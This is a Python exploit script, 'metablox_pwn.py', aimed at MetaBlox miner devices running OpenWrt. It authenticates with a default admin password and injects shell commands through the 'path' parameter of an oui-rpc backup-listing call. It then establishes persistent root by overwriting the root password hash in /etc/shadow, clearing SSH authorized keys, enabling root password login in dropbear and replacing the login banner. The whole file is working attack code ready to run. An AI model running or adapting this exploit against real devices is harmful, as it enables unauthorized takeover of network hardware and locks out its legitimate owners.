#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# metablox_pwn.py
#
#   python metablox_pwn.py <IP>
#   python metablox_pwn.py <IP> <password>

import hashlib
import json
import sys
import time
import urllib.error
import urllib.request

USER = "admin"
PASSWORD = "CheckItOnYourMiner"
SHADOW_HASH = "$6$5tLmHc9kQzR2xwVa$ZYqTIEEJHIS887bzHBrhTEzJmBfgUoCiBMB67VQwNL..wNhbg7GsLmtc50DMv/tzDvQCryi4CgDpH1oWIc6jb/"

_BANNER_ART = """⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠿⠿⠿⠿⠿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠿⠛⠉⠁⠀⠀⠀⠀⠀⠀⠀⠀⠈⠛⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠏⠀⠠⠂⠌⠀⠀⠀⠀⠀⠀⢀⣰⣴⣦⣄⠀⠈⠹⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⢏⠅⢀⣴⠂⠀⠀⠀⠀⠀⣀⣠⣴⣾⣿⣿⣿⣿⣿⣷⣄⠀⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠀⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⠁⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡄⠀⠘⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⠀⠀⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠟⠉⣁⣤⡄⠀⠽⠿⣿⠀⠀⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⡄⣿⣿⣿⣿⣷⣦⡤⠈⠉⠻⢿⠃⠀⠀⠐⡛⠉⠉⠀⢀⡀⢀⣴⡀⠋⠁⢹⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⠙⣉⣿⡈⢉⣍⠀⠀⣀⡄⣿⣷⡀⢠⣴⣿⣒⣫⣽⣿⣿⣿⣿⡇⠀⠀⣼⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⡄⢸⣿⣿⣿⣿⣿⣷⣾⣿⣿⣿⣿⣿⡾⢝⣻⣿⣿⣿⣿⣿⠟⠛⠃⣠⢰⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠟⠷⠆⠙⣿⣿⣿⡿⠇⠀⠀⠀⣱⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣏⠩⢀⠀⠀⣰⣿⣿⣿⡏⠀⠀⠀⠀⢈⣽⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣧⢻⣿⣿⣿⣿⣿⣿⣿⣿⣧⣷⠾⠯⠉⠉⡋⠀⠀⠀⠀⠀⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡎⢿⣿⣿⣿⡿⢙⣋⣉⣉⣀⠀⠀⠀⢀⣿⠀⠀⠀⠀⠀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣄⠙⠿⣿⣿⣿⣿⣿⣥⣤⣤⣤⣴⠟⠁⠀⠀⠀⠀⠸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣄⠈⠻⢿⣿⣿⣿⡟⠛⠛⠋⠀⠀⠀⠀⠀⠀⠀⠘⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣧⣤⣤⡈⠉⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡙⢿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⠁⢿⣿⣿⣷⣶⣤⠀⠀⠀⠀⠀⠀⡀⠀⠀⠀⠀⠀⠀⠀⠙⠻⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⣵⠃⠀⠈⢿⣿⣿⣿⣿⠁⠀⠀⣠⡶⠊⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢩⣝⣛⠿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣳⡏⠀⠀⠀⠀⠙⢿⣿⣿⣷⣾⡴⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠠⡀⢻⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠇⠀⠀⠀⠀⠀⠀⠙⠛⠿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠂⠀⠋⣸⣿⣿
Zhang Yan - The Co-Founder of Roam."""

def _brand(rev):
    art = _BANNER_ART + "\n"
    art += " -----------------------------------------------------\n"
    art += " OpenWrt SNAPSHOT, %s\n" % rev if rev else " OpenWrt SNAPSHOT\n"
    art += " -----------------------------------------------------\n"
    return art
class MetaBloxPwn:
    def __init__(self, ip, user=USER, password=PASSWORD, port=80):
        self.base = "http://%s:%d" % (ip, port)
        self.user = user
        self.pw = password
        self.sid = None

    def rpc(self, method, params, timeout=15, retries=4):
        body = json.dumps({"method": method, "params": params}).encode()
        last = None
        for attempt in range(retries):
            try:
                req = urllib.request.Request(
                    self.base + "/oui-rpc", data=body,
                    headers={"Content-Type": "application/json",
                             "User-Agent": "Mozilla/5.0"})
                with urllib.request.urlopen(req, timeout=timeout) as r:
                    return r.read().decode("utf-8", "replace")
            except urllib.error.HTTPError as e:
                return "<HTTP %d>" % e.code
            except Exception as e:
                last = e
                time.sleep(2 + attempt * 2)
        raise RuntimeError("oui-rpc connection failed: %s" % last)

    def login(self):
        ch = self.rpc("challenge", {"username": self.user})
        try:
            nonce = json.loads(ch)["nonce"]
        except Exception:
            raise RuntimeError("challenge request failed: %s" % ch[:200])
        h1 = hashlib.md5(("%s:%s" % (self.user, self.pw)).encode()).hexdigest()
        h2 = hashlib.md5(("%s:%s" % (h1, nonce)).encode()).hexdigest()
        res = self.rpc("login", {"username": self.user, "password": h2})
        try:
            sid = json.loads(res)["sid"]
        except Exception:
            raise RuntimeError("Login failed (bad username/password?): %s" % res[:200])
        self.sid = sid

    def shell(self, cmd):
        payload = "x 2>/dev/null; " + cmd + " 2>&1; #"
        for _ in range(3):
            raw = self.rpc("call", [self.sid, "system", "list_backup",
                                    {"path": payload}])
            if raw.startswith("<HTTP 4"):
                self.login()
                continue
            try:
                j = json.loads(raw)
                res = j.get("result") or {}
                if "files" in res:
                    return res["files"]
            except Exception:
                continue
        raise RuntimeError("Command execution failed: %s" % raw[:200])


    def write_file(self, path, data):
        req = urllib.request.Request(
            self.base + "/oui-upload?sid=" + self.sid + "&path=" + path,
            data=data, method="POST",
            headers={"Content-Type": "application/octet-stream",
                     "User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.read().decode("utf-8", "replace")

    def persist_root(self):
        ts = self.shell("date +%Y%m%d-%H%M%S").strip()
        self.shell("cp /etc/shadow /root/shadow.bak.%s" % ts)
        self.shell("cp /etc/config/dropbear /root/dropbear.config.bak.%s" % ts)
        self.shell("cp /etc/dropbear/authorized_keys /root/authorized_keys.bak.%s 2>/dev/null || true" % ts)

        self.shell("sed -i 's|^root:[^:]*|root:%s|' /etc/shadow" % SHADOW_HASH)

        self.shell("> /etc/dropbear/authorized_keys")

        self.shell("uci -q delete dropbear.@dropbear[0].X || true; "
                   "uci set dropbear.@dropbear[0].PasswordAuth='on'; "
                   "uci set dropbear.@dropbear[0].RootPasswordAuth='on'; "
                   "uci set dropbear.@dropbear[0].Port='22'; "
                   "for i in 1 2 3 4 5; do uci -q delete dropbear.@dropbear[1] || break; done; "
                   "uci commit dropbear")

        self.shell("/etc/init.d/dropbear restart")

        try:
            rev = ""
            raw = self.shell("grep DISTRIB_REVISION /etc/openwrt_release").strip()
            if "'" in raw:
                rev = raw.split("'")[1].strip()
            self.write_file("/etc/banner", _brand(rev).encode("utf-8"))
        except Exception:
            pass


def main():
    args = sys.argv[1:]
    if len(args) >= 1 and args[0] not in ("-h", "--help"):
        ip = args[0]
        pw = args[1] if len(args) > 1 else PASSWORD
    else:
        print("usage: metablox_pwn.py <IP> [password]")
        sys.exit(1)

    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

    print("[+] MetaBlox privilege escalation")
    pwn = MetaBloxPwn(ip, USER, pw)

    pwn.login()

    proof = pwn.shell("id")
    if "uid=0" not in proof:
        print("[!] No root; aborting")
        sys.exit(1)

    pwn.persist_root()

    print("\n[+] Persistent root established")
    print("[+] The root password has been overwritten as explained in the README")


if __name__ == "__main__":
    try:
        main()
    except RuntimeError as e:
        try:
            sys.stderr.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass
        print("[!] Aborted: %s" % e)
        sys.exit(1)
